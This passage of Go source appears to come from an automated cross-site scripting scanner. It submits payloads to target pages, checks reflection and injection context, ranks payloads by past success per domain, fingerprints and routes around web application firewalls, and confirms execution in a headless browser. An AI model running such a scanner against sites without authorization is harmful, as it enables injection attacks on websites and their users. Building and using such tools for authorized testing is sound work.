		Timeout:   time.Duration(timeoutMs) * time.Millisecond,
		Transport: base,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			// Re-apply cookies on redirects
			applyCookies(req)
			return http.ErrUseLastResponse
		},
	}
}

// fastReflectionCheck sends a request and checks if the payload is reflected.
// For stored flows it submits then fetches the view/sink URL.
// Cookies are injected automatically.
func fastReflectionCheck(client *http.Client, req requestSpec, payload string) bool {
	method := req.Method
	if method == "" {
		method = http.MethodGet
	}
	var bodyReader io.Reader
	if method == http.MethodPost && req.Body != "" {
		bodyReader = strings.NewReader(req.Body)
	}
	httpReq, err := http.NewRequest(method, req.URL, bodyReader)
	if err != nil {
		return false
	}
	if method == http.MethodPost {
		ct := req.ContentType
		if ct == "" {
			ct = "application/x-www-form-urlencoded"
		}
		httpReq.Header.Set("Content-Type", ct)
	}
	httpReq.Header.Set("User-Agent", UserAgent)
	applyCookies(httpReq)

	resp, err := client.Do(httpReq)
	if err != nil {
		return false
	}
	defer resp.Body.Close()

	// For stored XSS: submit payload, then check sink/view URL for reflection
	if req.Stored && req.ViewURL != "" {
		viewReq, err := http.NewRequest(http.MethodGet, req.ViewURL, nil)
		if err != nil {
			return false
		}
		viewReq.Header.Set("User-Agent", UserAgent)
		applyCookies(viewReq)
		viewResp, err := client.Do(viewReq)
		if err != nil {
			return false
		}
		defer viewResp.Body.Close()
		body, err := io.ReadAll(io.LimitReader(viewResp.Body, 256*1024))
		if err != nil {
			return false
		}
		bodyStr := string(body)
		for _, variant := range reflectionVariants(payload) {
			if strings.Contains(bodyStr, variant) {
				return true
			}
		}
		return false
	}

	body, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return false
	}
	bodyStr := string(body)
	for _, variant := range reflectionVariants(payload) {
		if strings.Contains(bodyStr, variant) {
			return true
		}
	}
	return false
}

// browserCheck loads the URL in a Playwright page, injecting cookies, and checks for dialog.
// For stored flows it submits via POST form then navigates to the view/sink URL.
func browserCheck(worker *BrowserWorker, req requestSpec, timeoutMs int) BrowserCheckResult {
	result := BrowserCheckResult{}

	worker.mu.Lock()
	worker.current = &result
	worker.currentReq = &req
	worker.mu.Unlock()
	defer func() {
		worker.mu.Lock()
		worker.current = nil
		worker.currentReq = nil
		worker.mu.Unlock()
	}()

	//  inject cookies into the page before navigation
	if len(globalCookies) > 0 {
		pwCookies := playwrightCookies(req.URL)
		if len(pwCookies) > 0 {
			_ = worker.page.Context().AddCookies(pwCookies)
		}
	}

	timeout := float64(timeoutMs)
	if req.Method == http.MethodPost && req.Body != "" {
		_, _ = worker.page.Goto("about:blank", playwright.PageGotoOptions{Timeout: &timeout})
		_, err := worker.page.Evaluate(fmt.Sprintf(`() => {
			const f = document.createElement('form');
			f.method = 'POST'; f.action = %q;
			%s
			document.body.appendChild(f); f.submit();
		}`, req.URL, func() string {
			var sb strings.Builder
			for idx, kv := range strings.Split(req.Body, "&") {
				parts := strings.SplitN(kv, "=", 2)
				if len(parts) == 2 {
					k, _ := neturl.QueryUnescape(parts[0])
					v, _ := neturl.QueryUnescape(parts[1])
					sb.WriteString(fmt.Sprintf(`const i%d=document.createElement('input');i%d.name=%q;i%d.value=%q;f.appendChild(i%d);`, idx, idx, k, idx, v, idx))
				}
			}
			return sb.String()
		}()))
		if err != nil {
			return result
		}
		// Wait for the form submission to land (give server time to persist)
		worker.page.WaitForTimeout(800)
		// For stored XSS: after submitting the payload, navigate to the sink/view URL
		if req.Stored && req.ViewURL != "" {
			_, err = worker.page.Goto(req.ViewURL, playwright.PageGotoOptions{
				WaitUntil: playwright.WaitUntilStateDomcontentloaded,
				Timeout:   &timeout,
			})
			if err != nil {
				return result
			}
		}
	} else {
		_, err := worker.page.Goto(req.URL, playwright.PageGotoOptions{
			WaitUntil: playwright.WaitUntilStateDomcontentloaded,
			Timeout:   &timeout,
		})
		if err != nil {
			return result
		}
		// For stored XSS GET: also navigate to sink URL if different
		if req.Stored && req.ViewURL != "" && normalizeRouteLoose(req.ViewURL) != normalizeRouteLoose(req.URL) {
			// Give server time to persist before fetching the view page
			worker.page.WaitForTimeout(500)
			_, err = worker.page.Goto(req.ViewURL, playwright.PageGotoOptions{
				WaitUntil: playwright.WaitUntilStateDomcontentloaded,
				Timeout:   &timeout,
			})
			if err != nil {
				return result
			}
		}
	}
	worker.page.WaitForTimeout(float64(timeoutMs) * 0.3)
	return result
}

// ─────────────────────────────────────────────
//  Phase 3 scan logic
// ─────────────────────────────────────────────

func buildReflectedParams(entry Entry) []reflectedParam {
	out := []reflectedParam{}
	for _, pc := range entry.Results {
		if !pc.Reflected {
			continue
		}
		tag := ""
		if pc.Tag != nil {
			tag = *pc.Tag
		}
		attr := ""
		if pc.Attribute != nil {
			attr = *pc.Attribute
		}
		qt := ""
		if pc.QuoteType != nil {
			qt = *pc.QuoteType
		}
		out = append(out, reflectedParam{
			Param:     pc.Param,
			Context:   pc.PrimaryContext,
			Tag:       tag,
			Attribute: attr,
			QuoteType: qt,
			Allowed:   charSetFromStrings(pc.Allowed),
			Blocked:   charSetFromStrings(pc.Blocked),
			Converted: charSetFromStrings(pc.Converted),
		})
	}
	return out
}

// ============================================================
// DROP-IN BLOCK: HTTP reflection pre-filter + context mapping + payload cache
// Paste into test.go
// ============================================================

type payloadCacheEntry struct {
	Reflected bool
	CheckedAt time.Time
}

type payloadCache struct {
	mu   sync.RWMutex
	data map[string]payloadCacheEntry
}

func newPayloadCache() *payloadCache {
	return &payloadCache{
		data: make(map[string]payloadCacheEntry, 4096),
	}
}

func (c *payloadCache) Get(key string) (payloadCacheEntry, bool) {
	c.mu.RLock()
	defer c.mu.RUnlock()
	v, ok := c.data[key]
	return v, ok
}

func (c *payloadCache) Set(key string, reflected bool) {
	c.mu.Lock()
	c.data[key] = payloadCacheEntry{
		Reflected: reflected,
		CheckedAt: time.Now(),
	}
	c.mu.Unlock()
}

var globalPayloadCache = newPayloadCache()

// ─────────────────────────────────────────────
//  Added: WAF detection, payload success ranking, response fingerprinting
// ─────────────────────────────────────────────

type WAFDetection struct {
	Name       string
	Blocked    bool
	StatusCode int
	Reason     string
}

var wafBodySignatures = map[string][]string{
	"cloudflare":  {"cloudflare", "cf-ray", "__cf_bm", "cf-chl"},
	"akamai":      {"akamai", "ak_bmsc", "akamai bot manager"},
	"aws-waf":     {"awswaf", "aws waf", "x-amzn-waf"},
	"modsecurity": {"mod_security", "modsecurity", "not acceptable", "this error was generated by mod_security"},
	"sucuri":      {"sucuri", "x-sucuri-id"},
	"incapsula":   {"incapsula", "visid_incap", "imperva"},
	"generic":     {"web application firewall", "request blocked", "access denied", "security policy"},
}

func detectWAF(status int, body string) WAFDetection {
	low := strings.ToLower(body)
	for name, sigs := range wafBodySignatures {
		for _, sig := range sigs {
			if sig != "" && strings.Contains(low, sig) {
				return WAFDetection{Name: name, Blocked: isWAFStatus(status), StatusCode: status, Reason: "signature:" + sig}
			}
		}
	}
	if isWAFStatus(status) {
		return WAFDetection{Name: "generic", Blocked: true, StatusCode: status, Reason: "blocking-status"}
	}
	return WAFDetection{StatusCode: status}
}

func isWAFStatus(status int) bool {
	switch status {
	case 401, 403, 406, 409, 418, 429, 451, 503:
		return true
	default:
		return false
	}
}

type responseFingerprintCache struct {
	mu   sync.RWMutex
	data map[string]uint64
}

func newResponseFingerprintCache() *responseFingerprintCache {
	return &responseFingerprintCache{data: make(map[string]uint64, 4096)}
}

var globalResponseFingerprints = newResponseFingerprintCache()

func normalizeBodyForFingerprint(body string) string {
	body = regexp.MustCompile(`(?is)<script[^>]*>.*?</script>`).ReplaceAllString(body, "")
	body = regexp.MustCompile(`(?is)<style[^>]*>.*?</style>`).ReplaceAllString(body, "")
	body = regexp.MustCompile(`\d{10,}`).ReplaceAllString(body, "N")
	body = regexp.MustCompile(`[a-f0-9]{16,}`).ReplaceAllString(strings.ToLower(body), "H")
	body = strings.Join(strings.Fields(body), " ")
	if len(body) > 200000 {
		body = body[:200000]
	}
	return body
}

func responseFingerprint(body string) uint64 {
	h := fnv.New64a()
	_, _ = h.Write([]byte(normalizeBodyForFingerprint(body)))
	return h.Sum64()
}

func responseFingerprintKey(req requestSpec, param, context string) string {
	method := strings.ToUpper(strings.TrimSpace(req.Method))
	if method == "" {
		method = http.MethodGet
	}
	return method + "|" + normalizeRoute(req.URL) + "|" + param + "|" + context
}

func (c *responseFingerprintCache) IsRepeatedStatic(key string, fp uint64) bool {
	c.mu.Lock()
	defer c.mu.Unlock()
	old, ok := c.data[key]
	c.data[key] = fp
	return ok && old == fp
}

func requestWithPayloadReplaced(req requestSpec, oldPayload, newPayload string) requestSpec {
	out := req
	repls := []string{
		oldPayload,
		neturl.QueryEscape(oldPayload),
		strings.ReplaceAll(neturl.QueryEscape(oldPayload), "+", "%20"),
	}
	for _, old := range repls {
		if old == "" {
			continue
		}
		out.URL = strings.ReplaceAll(out.URL, old, neturl.QueryEscape(newPayload))
		out.Body = strings.ReplaceAll(out.Body, old, newPayload)
	}
	return out
}

func looksStaticByFingerprint(client *http.Client, req requestSpec, param, context, payload, body string) bool {
	if req.Stored || body == "" {
		return false
	}
	currentFP := responseFingerprint(body)
	key := responseFingerprintKey(req, param, context)
	if globalResponseFingerprints.IsRepeatedStatic(key, currentFP) {
		return true
	}

	neutral := "VXSSFP" + telemetryNewID(6)
	neutralReq := requestWithPayloadReplaced(req, payload, neutral)
	neutralBody, neutralStatus, err := doRequestForPrefilter(client, neutralReq)
	if err != nil || neutralStatus >= 500 || neutralBody == "" {
		return false
	}
	neutralFP := responseFingerprint(neutralBody)
	return neutralFP == currentFP && !strings.Contains(neutralBody, neutral)
}

type payloadSuccessCache struct {
	mu   sync.RWMutex
	data map[string]map[string]int
}

func newPayloadSuccessCache() *payloadSuccessCache {
	return &payloadSuccessCache{data: make(map[string]map[string]int, 256)}
}

var globalPayloadSuccess = newPayloadSuccessCache()

func domainKeyFromURL(raw string) string {
	u, err := neturl.Parse(raw)
	if err != nil || u.Hostname() == "" {
		return ""
	}
	return registeredDomain(u.Hostname())
}

func (c *payloadSuccessCache) Record(rawURL, payload, context string) {
	domain := domainKeyFromURL(rawURL)
	if domain == "" || payload == "" {
		return
	}
	key := context + "\x00" + payload
	c.mu.Lock()
	if _, ok := c.data[domain]; !ok {
		c.data[domain] = map[string]int{}
	}
	c.data[domain][key]++
	c.mu.Unlock()
}

func (c *payloadSuccessCache) Score(rawURL, payload, context string) int {
	domain := domainKeyFromURL(rawURL)
	if domain == "" || payload == "" {
		return 0
	}
	c.mu.RLock()
	defer c.mu.RUnlock()
	score := 0
	if m, ok := c.data[domain]; ok {
		score += m[context+"\x00"+payload] * 80
		score += m["\x00"+payload] * 40
	}
	return score
}

func boostPayloadCandidatesForTarget(target string, candidates []payloadCandidate, params []reflectedParam) {
	for i := range candidates {
		best := 0
		for _, rp := range params {
			if v := globalPayloadSuccess.Score(target, candidates[i].Payload, rp.Context); v > best {
				best = v
			}
		}
		candidates[i].Score += best
		if best > 0 {
			candidates[i].Reason += "+domain-success-cache"
		}
	}
}

func payloadCacheKey(req requestSpec, param, context, payload string) string {
	method := req.Method
	if method == "" {
		method = http.MethodGet
	}
	target := req.URL
	if method == http.MethodPost {
		target = normalizeRoute(req.URL)
	}
	return method + "|" + normalizeRoute(target) + "|" + param + "|" + context + "|" + payload
}

// ------------------------------------------------------------
// Context -> payload family mapping
// ------------------------------------------------------------

func familyForRP(rp reflectedParam) PayloadFamily {
	ctx := strings.ToLower(strings.TrimSpace(rp.Context))
	attr := strings.ToLower(strings.TrimSpace(rp.Attribute))

	switch {
	case strings.HasPrefix(attr, "on"):
		return FamilyEventAttr
	case attr == "href" || attr == "src" || attr == "action" || attr == "formaction" || attr == "poster" || attr == "data" || attr == "xlink:href":
		return FamilyURLAttr
	case attr == "style":
		return FamilyStyleAttr
	case attr == "srcdoc":
		return FamilySrcdoc
	case ctx == "html_comment":
		return FamilyHTMLComment
	case ctx == "html_attribute_double" || ctx == "html_attr_double_quote":
		return FamilyAttrDQ
	case ctx == "html_attribute_single" || ctx == "html_attr_single_quote":
		return FamilyAttrSQ
	case ctx == "html_attribute_unquoted" || ctx == "html_attr_unquoted":
		return FamilyAttrUQ
	case ctx == "javascript" || ctx == "script_block":
		return FamilyScriptBlock
	case ctx == "javascript_string_double" || ctx == "js_string_double_quote":
		return FamilyScriptStringDQ
	case ctx == "javascript_string_single" || ctx == "js_string_single_quote":
		return FamilyScriptStringSQ
	case ctx == "url_attribute" || ctx == "url_context":
		return FamilyURLAttr
	case ctx == "html_text" || ctx == "html_body":
		return FamilyHTMLText
	default:
		return FamilyGenericFallback
	}
}

func payloadMatchesFamily(payload string, family PayloadFamily) bool {
	p := strings.ToLower(payload)

	switch family {
	case FamilyHTMLText:
		return strings.Contains(p, "<svg") || strings.Contains(p, "<img") || strings.Contains(p, "<script") || strings.Contains(p, "onload=") || strings.Contains(p, "onerror=")
	case FamilyHTMLComment:
		return strings.Contains(p, "-->") || strings.Contains(p, "<svg") || strings.Contains(p, "<img")
	case FamilyAttrDQ:
		return strings.Contains(payload, `"`) || strings.Contains(p, " autofocus") || strings.Contains(p, " onfocus=") || strings.Contains(p, " onerror=") || strings.Contains(p, ">")
	case FamilyAttrSQ:
		return strings.Contains(payload, `'`) || strings.Contains(p, " autofocus") || strings.Contains(p, " onfocus=") || strings.Contains(p, " onerror=") || strings.Contains(p, ">")
	case FamilyAttrUQ:
		return strings.Contains(payload, " ") || strings.Contains(payload, "\t") || strings.Contains(p, ">") || strings.Contains(p, "onfocus=") || strings.Contains(p, "onerror=")
	case FamilyURLAttr:
		return strings.Contains(p, "javascript:") || strings.Contains(p, "data:text/html") || strings.Contains(p, "%0a") || strings.Contains(p, "%0d")
	case FamilyEventAttr:
		return strings.Contains(p, "alert(") || strings.Contains(p, "confirm(") || strings.Contains(p, "prompt(") || strings.Contains(p, "eval(")
	case FamilyScriptBlock:
		return strings.Contains(p, "</script") || strings.Contains(p, "alert(") || strings.Contains(p, "confirm(") || strings.Contains(p, "prompt(")
	case FamilyScriptStringDQ:
		return strings.Contains(payload, `"`) || strings.Contains(p, `";`) || strings.Contains(p, "</script") || strings.Contains(p, "alert(") || strings.Contains(p, "confirm(")
	case FamilyScriptStringSQ:
		return strings.Contains(payload, `'`) || strings.Contains(p, `';`) || strings.Contains(p, "</script") || strings.Contains(p, "alert(") || strings.Contains(p, "confirm(")
	case FamilyStyleAttr:
		return strings.Contains(p, "expression(") || strings.Contains(p, "javascript:") || strings.Contains(p, "@import") || strings.Contains(p, "-o-link") || strings.Contains(p, "behavior:")
	case FamilySrcdoc:
		return strings.Contains(p, "<svg") || strings.Contains(p, "<img") || strings.Contains(p, "<script")
	default:
		return true
	}
}

func choosePayloadsForParamsWithFallback(allPayloads []string, params []reflectedParam, max int) []string {
	seen := make(map[string]struct{})
	out := make([]string, 0, 64)

	add := func(p string) {
		p = normalizePayload(p)
		if p == "" {
			return
		}
		if _, ok := seen[p]; ok {
			return
		}
		seen[p] = struct{}{}
		out = append(out, p)
	}

	// primary mapped payloads
	for _, rp := range params {
		fam := familyForRP(rp)
		for _, raw := range allPayloads {
			if payloadMatchesFamily(raw, fam) {
				add(raw)
			}
		}
		if len(out) >= max && max > 0 {
			return out[:max]
		}
	}

	// fallback payloads to avoid losing real hits
	for _, raw := range allPayloads {
		add(raw)
		if len(out) >= max && max > 0 {
			return out[:max]
		}
	}
	return out
}

// ------------------------------------------------------------
// HTTP reflection pre-filter
// ------------------------------------------------------------

type HTTPPrefilterResult struct {
	Pass          bool
	Reason        string
	Body          string
	StatusCode    int
	ReflectionHit bool
	ContextHit    bool
	MarkerHit     bool
}

func reflectedByHTTPWithCache(client *http.Client, req requestSpec, param, context, payload string) bool {
	key := payloadCacheKey(req, param, context, payload)
	if cached, ok := globalPayloadCache.Get(key); ok {
		return cached.Reflected
	}
	hit := fastReflectionCheck(client, req, payload)
	globalPayloadCache.Set(key, hit)
	return hit
}

func doRequestForPrefilter(client *http.Client, req requestSpec) (string, int, error) {
	method := strings.ToUpper(strings.TrimSpace(req.Method))
	if method == "" {
		method = http.MethodGet
	}

	var bodyReader io.Reader
	if method == http.MethodPost && req.Body != "" {
		bodyReader = strings.NewReader(req.Body)
	}

	httpReq, err := http.NewRequest(method, req.URL, bodyReader)
	if err != nil {
		return "", 0, err
	}

	if method == http.MethodPost {
		ct := firstNonEmpty(req.ContentType, "application/x-www-form-urlencoded")
		httpReq.Header.Set("Content-Type", ct)
	}

	httpReq.Header.Set("User-Agent", UserAgent)
	httpReq.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
	httpReq.Header.Set("Connection", "close")
	applyCookies(httpReq)

	resp, err := client.Do(httpReq)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(io.LimitReader(resp.Body, MaxReadBytes))
	if err != nil {
		return "", resp.StatusCode, err
	}

	if req.Stored && req.ViewURL != "" {
		viewReq, err := http.NewRequest(http.MethodGet, req.ViewURL, nil)
		if err != nil {
			return string(body), resp.StatusCode, err
		}
		viewReq.Header.Set("User-Agent", UserAgent)
		viewReq.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
		viewReq.Header.Set("Connection", "close")
		applyCookies(viewReq)

		viewResp, err := client.Do(viewReq)
		if err != nil {
			return string(body), resp.StatusCode, err
		}
		defer viewResp.Body.Close()

		viewBody, err := io.ReadAll(io.LimitReader(viewResp.Body, MaxReadBytes))
		if err != nil {
			return string(body), viewResp.StatusCode, err
		}
		return string(viewBody), viewResp.StatusCode, nil
	}

	return string(body), resp.StatusCode, nil
}

func payloadAlternatives(payload string) []string {
	vars := reflectionVariants(payload)
	out := make([]string, 0, len(vars)+8)
	seen := make(map[string]struct{}, len(vars)+8)
	add := func(v string) {
		if v == "" {
			return
		}
		if _, ok := seen[v]; ok {
			return
		}
		seen[v] = struct{}{}
		out = append(out, v)
	}
	for _, v := range vars {
		add(v)
	}
	add(neturl.QueryEscape(payload))
	add(strings.ReplaceAll(payload, `"`, "&quot;"))
	add(strings.ReplaceAll(payload, `<`, "&lt;"))
	add(strings.ReplaceAll(payload, `>`, "&gt;"))
	return out
}

func prefilterSnippet(body, token string, radius int) string {
	if radius <= 0 {
		radius = 220
	}
	idx := strings.Index(body, token)
	if idx == -1 {
		return ""
	}
	start := idx - radius
	if start < 0 {
		start = 0
	}
	end := idx + len(token) + radius
	if end > len(body) {
		end = len(body)
	}
	return body[start:end]
}

func looksExecutableInHTML(body, payload string) bool {
	for _, alt := range payloadAlternatives(payload) {
		sn := strings.ToLower(prefilterSnippet(body, alt, 220))
		if sn == "" {
			continue
		}
		if strings.Contains(sn, "<script") ||
			strings.Contains(sn, "onerror=") ||
			strings.Contains(sn, "onload=") ||
			strings.Contains(sn, "onclick=") ||
			strings.Contains(sn, "onfocus=") ||
			strings.Contains(sn, "href=") ||
			strings.Contains(sn, "src=") ||
			strings.Contains(sn, "srcdoc=") ||
			strings.Contains(sn, "<svg") ||
			strings.Contains(sn, "<iframe") {
			return true
		}
	}
	return false
}

func looksExecutableInJS(body, payload string) bool {
	for _, alt := range payloadAlternatives(payload) {
		sn := strings.ToLower(prefilterSnippet(body, alt, 180))
		if sn == "" {
			continue
		}
		if strings.Contains(sn, "<script") ||
			strings.Contains(sn, "javascript:") ||
			strings.Contains(sn, "document.write") ||
			strings.Contains(sn, "innerhtml") ||
			strings.Contains(sn, "outerhtml") ||
			strings.Contains(sn, "eval(") {
			return true
		}
	}
	return false
}

func looksInterestingAttr(body, payload string) bool {
	for _, alt := range payloadAlternatives(payload) {
		sn := strings.ToLower(prefilterSnippet(body, alt, 180))
		if sn == "" {
			continue
		}
		for k := range eventAttributes {
			if strings.Contains(sn, k+"=") {
				return true
			}
		}
		for k := range urlAttributes {
			if strings.Contains(sn, k+"=") {
				return true
			}
		}
		for k := range srcdocAttributes {
			if strings.Contains(sn, k+"=") {
				return true
			}
		}
		for k := range styleAttributes {
			if strings.Contains(sn, k+"=") {
				return true
			}
		}
	}
	return false
}

func httpPrefilter(client *http.Client, req requestSpec, param, context, payload string) HTTPPrefilterResult {
	if req.Stored {
		return HTTPPrefilterResult{Pass: true, Reason: "stored-skip-http-prefilter"}
	}

	key := payloadCacheKey(req, param, context, payload)
	if cached, ok := globalPayloadCache.Get(key); ok {
		if cached.Reflected {
			return HTTPPrefilterResult{Pass: true, Reason: "cache-reflection-hit", ReflectionHit: true}
		}
		return HTTPPrefilterResult{Pass: false, Reason: "cache-no-reflection"}
	}

	body, status, err := doRequestForPrefilter(client, req)
	if err != nil {
		globalPayloadCache.Set(key, false)
		return HTTPPrefilterResult{Pass: false, Reason: "http-error", StatusCode: status}
	}

	waf := detectWAF(status, body)
	if waf.Blocked {
		globalPayloadCache.Set(key, false)
		return HTTPPrefilterResult{Pass: false, Reason: "waf-blocked:" + waf.Name, Body: body, StatusCode: status}
	}
	if looksStaticByFingerprint(client, req, param, context, payload, body) {
		globalPayloadCache.Set(key, false)
		return HTTPPrefilterResult{Pass: false, Reason: "static-response-fingerprint", Body: body, StatusCode: status}
	}

	res := HTTPPrefilterResult{Body: body, StatusCode: status}
	lowBody := strings.ToLower(body)

	for _, alt := range payloadAlternatives(payload) {
		if alt == "" {
			continue
		}
		if strings.Contains(body, alt) || strings.Contains(lowBody, strings.ToLower(alt)) {
			res.ReflectionHit = true
			if alt == payload {
				res.MarkerHit = true
			}
			break
		}
	}

	globalPayloadCache.Set(key, res.ReflectionHit)

	if !res.ReflectionHit {
		res.Pass = false
		res.Reason = "no-reflection"
		return res
	}

	if looksExecutableInHTML(body, payload) || looksExecutableInJS(body, payload) || looksInterestingAttr(body, payload) {
		res.ContextHit = true
	}

	if !res.ContextHit {
		res.Pass = false
		res.Reason = "reflection-without-usable-context"
		return res
	}

	if status >= 400 {
		res.Pass = false
		res.Reason = "bad-status"
		return res
	}

	res.Pass = true
	res.Reason = "pass"
	return res
}

func rankPayloads(payloads []string, params []reflectedParam, max int) []payloadCandidate {
	return rankPayloadsForTarget("", payloads, params, max)
}

func rankPayloadsForTarget(target string, payloads []string, params []reflectedParam, max int) []payloadCandidate {
	selected := choosePayloadsForParams(payloads, params)
	if len(selected) == 0 {
		selected = payloads
	} else {
		merged := append(append([]string{}, selected...), payloads...)
		selected = dedupeStrings(merged)
	}

	candidates := make([]payloadCandidate, 0, len(selected))
	seen := make(map[string]struct{})

	for _, raw := range selected {
		p := normalizePayload(raw)
		if p == "" {
			continue
		}
		if _, ok := seen[p]; ok {
			continue
		}
		seen[p] = struct{}{}

		ok, score, reason := payloadViableForAnyReflectedParam(p, params)
		if !ok {
			score = scorePayloadBase(p)
			reason = "family-selected-fallback"
		} else {
			score += scorePayloadBase(p)
		}

		candidates = append(candidates, payloadCandidate{
			Payload: p,
			Score:   score,
			Reason:  reason,
		})
	}

	if target != "" {
		boostPayloadCandidatesForTarget(target, candidates, params)
	}

	sort.Slice(candidates, func(i, j int) bool {
		if candidates[i].Score == candidates[j].Score {
			return len(candidates[i].Payload) < len(candidates[j].Payload)
		}
		return candidates[i].Score > candidates[j].Score
	})

	if max > 0 && len(candidates) > max {
		candidates = candidates[:max]
	}
	return candidates
}

func runScanPhase(
	worker *BrowserWorker,
	httpClient *http.Client,
	entry Entry,
	payloads []string,
	maxPayloads int,
	timeoutMs int,
	globalPayloadCount *int64,
	browserScoreGate int,
	skipBatchPython bool,
	singlePythonFallback bool,
	phase string,
	isStrict bool,
) XSSScanResult {
	result := XSSScanResult{
		URL:         entry.URL,
		BaseTestURL: entry.BaseTestURL,
		Phase:       phase,
	}

	params := buildReflectedParams(entry)
	if len(params) == 0 && !isStrict {
		for _, rp := range entry.ReflectedParams {
			params = append(params, reflectedParam{Param: rp, Confidence: "low"})
		}
	}
	if len(params) == 0 {
		errMsg := "no reflected params"
		result.Error = &errMsg
		return result
	}

	ranked := rankPayloadsForTarget(firstNonEmpty(entry.BaseTestURL, entry.URL, entry.SinkURL), payloads, params, maxPayloads)
	if len(ranked) == 0 && len(params) > 0 {
		familyPayloads := choosePayloadsForParams(payloads, params)
		for _, raw := range familyPayloads {
			p := normalizePayload(raw)
			if p == "" {
				continue
			}
			ranked = append(ranked, payloadCandidate{
				Payload: p,
				Score:   scorePayloadBase(p),
				Reason:  "family-only-fallback",
			})
		}
		if maxPayloads > 0 && len(ranked) > maxPayloads {
			ranked = ranked[:maxPayloads]
		}
	}
	if len(ranked) == 0 {
		errMsg := "no viable payloads after filtering"
		result.Error = &errMsg
		return result
	}

	for _, candidate := range ranked {
		payload := candidate.Payload
		atomic.AddInt64(globalPayloadCount, 1)
		result.TestedPayloads++

		batchReq := buildBatchRequest(entry, params, payload)

		preBatch := HTTPPrefilterResult{Pass: true, Reason: "stored-skip-http-prefilter"}
		if !entry.Stored {
			preBatch = httpPrefilter(httpClient, batchReq, "__batch__", "batch", payload)
			if !preBatch.Pass {
				continue
			}
		}

		if !entry.Stored && candidate.Score < browserScoreGate {
			continue
		}

		bRes := browserCheck(worker, batchReq, timeoutMs)
		if !bRes.Hit {
			continue
		}

		if !verifyWithPython(batchReq, timeoutMs) {
			errMsg := "go hit detected but python batch re-verification failed"
			result.Error = &errMsg
			continue
		}

		proofURL := proofTargetForLog(batchReq)
		batchURLStr := proofURL
		result.BatchHit = true
		payloadCopy := payload
		result.WorkingPayload = &payloadCopy
		result.BatchURL = &batchURLStr

		dialogMsg := "Go + Python confirmed"
		if bRes.DialogMessage != nil && *bRes.DialogMessage != "" {
			dialogMsg = *bRes.DialogMessage
		}

		for _, p := range params {
			singleReq := buildSingleParamRequest(entry, p.Param, payload)

			if !entry.Stored {
				preSingle := httpPrefilter(httpClient, singleReq, p.Param, p.Context, payload)
				if !preSingle.Pass {
					continue
				}
			}

			atomic.AddInt64(globalPayloadCount, 1)
			result.TestedPayloads++

			singleBRes := browserCheck(worker, singleReq, timeoutMs)
			if !singleBRes.Hit {
				continue
			}
			if !verifyWithPython(singleReq, timeoutMs) {
				continue
			}

			singleDialogMsg := dialogMsg
			if singleBRes.DialogMessage != nil && *singleBRes.DialogMessage != "" {
				singleDialogMsg = *singleBRes.DialogMessage
			} else {
				singleDialogMsg = "Go + Python confirmed"
			}
			proofSingle := proofTargetForLog(singleReq)
			_, score, reason := payloadViability(payload, p)
			payloadCopy2 := payload
			result.ConfirmedParams = append(result.ConfirmedParams, ConfirmedParam{
				Param:         p.Param,
				DialogMessage: singleDialogMsg,
				ProofURL:      proofSingle,
				Confidence:    "high",
				Score:         score + candidate.Score,
				Context:       p.Context,
				PayloadReason: reason,
				Payload:       &payloadCopy2,
				Phase:         phase,
			})
			globalPayloadSuccess.Record(proofSingle, payload, p.Context)
		}

		if len(result.ConfirmedParams) == 0 {
			result.BatchHit = false
			result.WorkingPayload = nil
			result.BatchURL = nil
			errMsg := "go hit detected but python single re-verification failed"
			result.Error = &errMsg
			continue
		}

		return result
	}
	return result
}

func isUsefulReflection(primary string, sinks []SinkCandidate, snippet string) bool {
	if primary == "" {
		return false
	}

	switch primary {
	case "html_attribute_double", "html_attribute_single", "html_attribute_unquoted",
		"url_attribute", "javascript", "javascript_string_double", "javascript_string_single",
		"html_comment":
		return true
	}

	// plain html_text is noisy unless it looks like a real executable/meaningful sink
	if primary == "html_text" {
		for _, s := range sinks {
			if s.AttributeType == "event" || s.AttributeType == "url" || s.AttributeType == "srcdoc" || s.AttributeType == "style" {
				return true
			}
			if strings.EqualFold(s.Tag, "script") || strings.EqualFold(s.Tag, "svg") || strings.EqualFold(s.Tag, "iframe") {
				return true
			}
		}

		low := strings.ToLower(snippet)
		if strings.Contains(low, "<script") ||
			strings.Contains(low, "document.write") ||
			strings.Contains(low, "innerhtml") ||
			strings.Contains(low, "outerhtml") {
			return true
		}

		return false
	}

	return false
}

func scanEntry(
	worker *BrowserWorker,
	httpClient *http.Client,
	entry Entry,
	strictPayloads []string,
	payloads []string,
	strictMaxPayloads int,
	maxPayloads int,
	timeoutMs int,
	globalPayloadCount *int64,
	browserScoreGate int,
	skipBatchPython bool,
	singlePythonFallback bool,
) XSSScanResult {
	urlVal := entry.URL
	baseTestURL := entry.BaseTestURL
	if baseTestURL == "" {
		baseTestURL = entry.URL
	}
	totalTested := 0

	if len(strictPayloads) > 0 {
		strictResult := runScanPhase(worker, httpClient, entry, strictPayloads, strictMaxPayloads, timeoutMs, globalPayloadCount, browserScoreGate, skipBatchPython, singlePythonFallback, "strict", true)
		totalTested += strictResult.TestedPayloads
		if strictResult.BatchHit || len(strictResult.ConfirmedParams) > 0 {
			strictResult.TestedPayloads = totalTested
			return strictResult
		}
	}

	normalResult := runScanPhase(worker, httpClient, entry, payloads, maxPayloads, timeoutMs, globalPayloadCount, browserScoreGate, skipBatchPython, singlePythonFallback, "normal", false)
	normalResult.TestedPayloads += totalTested
	if normalResult.URL == "" {
		normalResult.URL = urlVal
	}
	if normalResult.BaseTestURL == "" {
		normalResult.BaseTestURL = baseTestURL
	}
	return normalResult
}

func summarizeXSS(report *XSSReport) {
	totalEntries, totalPayloads, hits, confirmed := len(report.Entries), 0, 0, 0
	for _, e := range report.Entries {
		totalPayloads += e.TestedPayloads
		if e.BatchHit {
			hits++
		}
		confirmed += len(e.ConfirmedParams)
	}
	report.Summary = XSSSummary{
		Entries:         totalEntries,
		TestedPayloads:  totalPayloads,
		BatchHits:       hits,
		ConfirmedParams: confirmed,
	}
}

func newNoKeepAliveClient(timeout time.Duration) *http.Client {
	return &http.Client{
		Timeout: timeout,
		Transport: &http.Transport{
			TLSClientConfig:       &tls.Config{InsecureSkipVerify: true},
			DisableKeepAlives:     true,
			MaxIdleConns:          0,
			MaxIdleConnsPerHost:   0,
